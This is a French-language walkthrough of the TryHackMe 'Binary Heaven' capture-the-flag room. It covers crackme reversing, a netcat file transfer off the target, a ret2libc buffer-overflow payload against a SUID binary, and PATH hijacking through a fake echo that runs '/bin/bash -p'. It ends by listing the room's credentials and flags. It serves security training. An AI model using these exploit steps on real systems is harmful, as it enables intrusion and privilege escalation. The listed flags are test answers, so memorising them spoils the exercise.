# TRYHACKME : BINARY HEAVEN
<br>

!['image'](IMAGES/profil.png)
<br>

To enter into heaven, you have to first show if you are worthy or not. Here are 2 angels from the heaven of binaries, approach them with joy and you shall receive happiness.
<br>

**SHA-256checksum: 5bdb0828249ef7a8fb84b5040a4ae6735e7c9269ab1f288ca32be1cf5e96d86d**

- objdump est un outil de ligne de commande qui permet d'inspecter et d'analyser des fichier binaire comme les elf ou .o

```text
objdump -d -M intel angel_A
```
<br>

!['images'](IMAGES/1.png)
<br>

ici si on observe bien y'a 2 operation exemple on a notre mot c il fait **( c  xor  4 ) + 8**
le xor est reversible donc on peut faire **( c - 8 ) xor 4** pour retrouver notre cle .
<br>

on l'utilise ici avec l'option .data pour inspecter les metadonnes du fichier

```text
objdump -s -j .data angel_A
```

```bash
cat <<'EOF' > script.py
valeurs = [0x6b,0x79,0x6d,0x7e,0x68,0x75,0x6d,0x72]
result =[]
for valeur in valeurs :
 resultat = (valeur - 8)^4;
 result.append(chr(resultat))
print("".join(result))
EOF
```
<br><br>

!['image'](IMAGES/2.png)
<br><br>

ON N'A LE MOT D'UTILISATEUR NOW TROUVONS LE MOT DE PASSE POUR LE SSH
qaund on ouvre angel_B dan **GHIDRA** on a une fonction **runtime.memequal**
qui permet de comparer les mots , avant juste l'appel de la fonction avec **CALL** 
<br><br>

!['image'](IMAGES/3.png)
<br><br>

il y'a un (Load effective address) LEA qui calcule l'addresse mémoire et la stocke dans un registre,
sans jamais lire la valeur située à cette adresse.


QUAND VOUS CLIQUEZ SUR LA FONCTION **runtime.memequal**


il doit d'abord poser les parametre sur la pile (stack pointer) avant d'appeler la fonction **runtime.memequal**
donc l'addresse correspond a celle ou notre password a ete sauvegarde . quand on le clique on a ca 
<br><br>

!['image'](IMAGES/4.png)
<br><br>

PASSWORD  :  **GOg0esGrrr!**
<br><br>

!['image'](IMAGES/5.png)
<br><br>

le fichier pwn_me est un *SUID*,trouvons ce qu'il contient

```text
-nc -lvnp 4444 < /usr/local/bin/sudo
Listening on [0.0.0.0] (family 0, port 4444)
Connection from [$IP] port 4444 [tcp/*] accepted (family 2, sport 42142)

nc 10.129.136.166 4444 > sudo

┌──(jokerzinho㉿kali)-[~/Desktop/TRYHACKME/WRITE-UP/BINARY-HEAVEN]
└─$ file sudo
sudo: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=cc9eb3eee6dd822b70a96264ff373e4950744760, with debug_info, not stripped
```
<br><br>
TROUVONS LE BILBIOTEQUE OU SE TROUVE system()

```bash
ldd pwn_me
readelf -s /lib32/libc.so.6 | grep 'system'
strings -a -t -x /lib32/libc.so.6 | grep '/bin/bash'
```
<br><br>

!['image'](IMAGES/6.png)
<br><br>

- VERIFICATION AUTOMATIQUE DES MIS A JOUR
POUR NE PAS STAGNER SUR LES PROBLEME DE MIS A JOUR DE PWNTOOLS VIDER LE REPERTOIRE UPDATE
```bash
mkdir -p ~/.cache
echo never > ~/.cache/.pwntools-cache-3.5/update
```
offset-system = '0x3a950'
offset-binsh  = '0x15910b'

p.recvuntil("System is at: ") : on attend que le program affiche exactement ca et on recupere<br>
l'addresse apres ca avec recvline().strip .
leak = int(p.recvline().strip(), 16) : L le nombre hexadécimal affiché juste après (par exemple 0xf7e12950)<br>
et le stocke dans la variable leak.  c'est l'addresse reelle de la fonction system().

on calcule l'addresse exact ou commence la  libc en memoire : libc_base = leak - system_offset,<br>
et on ajoute la distance ou se trouve /bin/sh avec binsh = libc_base + binsh_offset<br>

b"A" * 32 : On remplit la memoire (buffer) 32 lettres A<br>
p32(leak) : On ecrase l'adresse de retour avec l'adresse de system().<br>
p32(0xdeadbeef) : C'est une fausse adresse de retour pour la system().<br>
p32(binsh) : C'est l'argument passé à system(). le program va executer ici system("/bin/sh")<br>

p.sendline(payload) : On envoie avec ca e<br>
p.interactive()

**LE SCRIPT SE TROUVE DANS LE FICHIER script.py**
<br><br>

!['image'](IMAGES/7.png)
<br><br>
```text
guardian@heaven:~$ python3 script.py
[*] '/home/guardian/pwn_me'
    Arch:     i386-32-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] '/lib32/libc.so.6'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Starting local process './pwn_me': pid 2087
[*] Switching to interactive mode
$ whoami
binexgod
$ ls
fich  guardian_flag.txt  pwn_me  script.py  s.py
$ cd /home/binexgod
$ ls
binexgod_flag.txt  secret_of_heaven  vuln  vuln.c
$ cat binexgod_flag.txt
THM{b1n3xg0d_pwn3d}
```

### ESCALADE DE PRIVLEGE

```text
$ ls
binexgod_flag.txt  secret_of_heaven  vuln  vuln.c
$ cat vuln.c
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <sys/types.h>
#include <stdio.h>

int main(int argc, char **argv, char **envp)
{
  gid_t gid;
  uid_t uid;
  gid = getegid();
  uid = geteuid();

  setresgid(gid, gid, gid);
  setresuid(uid, uid, uid);

  system("/usr/bin/env echo Get out of heaven lol");
}
 ```
 APERCU DU FICHIER vuln.c QUI EST DEJA DANS LE REPERTOIRE
 #### PATH HIJACKING
 ```bash
cat <<'EOF' > /tmp/echo
#!/bin/bash
/bin/bash -p
EOF
##Cette commande ajoute le dossier /tmp tout en haut de la liste de priorite des dossiers ou Linux cherche les programmes a execute
export PATH=/tmp:$PATH
## ON donne les droit er on lance le binaire
 ```
 <br><br>

!['image'](IMAGES/8.png)
<br><br>

```text
Username      : guardian
password      : GOg0esGrrr!
flag 1        : THM{crack3d_th3_gu4rd1an}
binexgod flag : THM{b1n3xg0d_pwn3d}
root flag     : THM{r00t_of_th3_he4v3n}
```